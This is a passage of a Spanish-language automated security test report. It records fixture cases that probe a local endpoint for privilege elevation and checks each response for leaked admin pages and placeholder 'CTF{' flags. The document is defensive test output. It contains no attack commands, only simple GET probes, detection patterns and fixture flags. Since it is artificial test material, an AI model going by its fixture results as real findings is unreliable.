    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=2.37 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 46. XT-B-L5-02-302-chain
- Nombre: [B] 302-chain
- Nivel: L5 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l5-302-chain | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=1.45 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=3.71 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=2.4 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 47. XT-B-L5-03-200-admin-flag
- Nombre: [B] 200-admin-flag
- Nivel: L5 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l5-200-admin | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
  - Intento p: HTTP=200 ms=1.11 control=CONTROL_FALLIDO canario=None
    - Evidencia: 1>Panel de AdministraciÃ³n</h1><p>FLAG: CTF{fixture_flag}</p><h3>Usuarios del Sistem | n</h1><p>FLAG: CTF{fixture_flag}</p><h3>Usuarios del Sistema</h3></html>
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
  - Intento p: HTTP=200 ms=2.13 control=CONTROL_FALLIDO canario=None
    - Evidencia: 1>Panel de AdministraciÃ³n</h1><p>FLAG: CTF{fixture_flag}</p><h3>Usuarios del Sistem | n</h1><p>FLAG: CTF{fixture_flag}</p><h3>Usuarios del Sistema</h3></html>
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
  - Intento p: HTTP=200 ms=1.79 control=CONTROL_FALLIDO canario=None
    - Evidencia: 1>Panel de AdministraciÃ³n</h1><p>FLAG: CTF{fixture_flag}</p><h3>Usuarios del Sistem | n</h1><p>FLAG: CTF{fixture_flag}</p><h3>Usuarios del Sistema</h3></html>
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'

## 48. XT-B-L5-04-slow-3s-403
- Nombre: [B] slow-3s-403
- Nivel: L5 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l5-slow-403 | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=3002.78 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=3002.28 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=3003.32 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 49. XT-B-L5-05-timeout-8s
- Nombre: [B] timeout-8s
- Nivel: L5 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l5-timeout | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: ERROR_EJECUCION | Obtenido por pasada: ['ERROR_EJECUCION', 'ERROR_EJECUCION', 'ERROR_EJECUCION'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=ERROR_EJECUCION intentos=1/2 defectos=0
  - Evidencia resumen: Error al ejecutar sondas: Error de conexión o timeout: HTTPConnectionPool(host='127.0.0.1', port=28610): Read timed out. (read timeout=6.0)
  - Intento p: HTTP=None ms=6007.25 control=ERROR_EJECUCION canario=None
    - Evidencia: 
    - Nota: Error de conexión o timeout: HTTPConnectionPool(host='127.0.0.1', port=28610): Read timed out. (read timeout=6.0)
- Pasada 2: estado=ERROR_EJECUCION intentos=1/2 defectos=0
  - Evidencia resumen: Error al ejecutar sondas: Error de conexión o timeout: HTTPConnectionPool(host='127.0.0.1', port=28610): Read timed out. (read timeout=6.0)
  - Intento p: HTTP=None ms=6004.7 control=ERROR_EJECUCION canario=None
    - Evidencia: 
    - Nota: Error de conexión o timeout: HTTPConnectionPool(host='127.0.0.1', port=28610): Read timed out. (read timeout=6.0)
- Pasada 3: estado=ERROR_EJECUCION intentos=1/2 defectos=0
  - Evidencia resumen: Error al ejecutar sondas: Error de conexión o timeout: HTTPConnectionPool(host='127.0.0.1', port=28610): Read timed out. (read timeout=6.0)
  - Intento p: HTTP=None ms=6006.31 control=ERROR_EJECUCION canario=None
    - Evidencia: 
    - Nota: Error de conexión o timeout: HTTPConnectionPool(host='127.0.0.1', port=28610): Read timed out. (read timeout=6.0)

## 50. XT-B-L5-06-200-latin1-body
- Nombre: [B] 200-latin1-body
- Nivel: L5 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l5-latin1-leak | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'
  - Intento p: HTTP=200 ms=27.97 control=CONTROL_FALLIDO canario=None
    - Evidencia: <h1>Administración</h1> CTF{latin1_flag}
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'
  - Intento p: HTTP=200 ms=24.2 control=CONTROL_FALLIDO canario=None
    - Evidencia: <h1>Administración</h1> CTF{latin1_flag}
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'
  - Intento p: HTTP=200 ms=6.53 control=CONTROL_FALLIDO canario=None
    - Evidencia: <h1>Administración</h1> CTF{latin1_flag}
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'
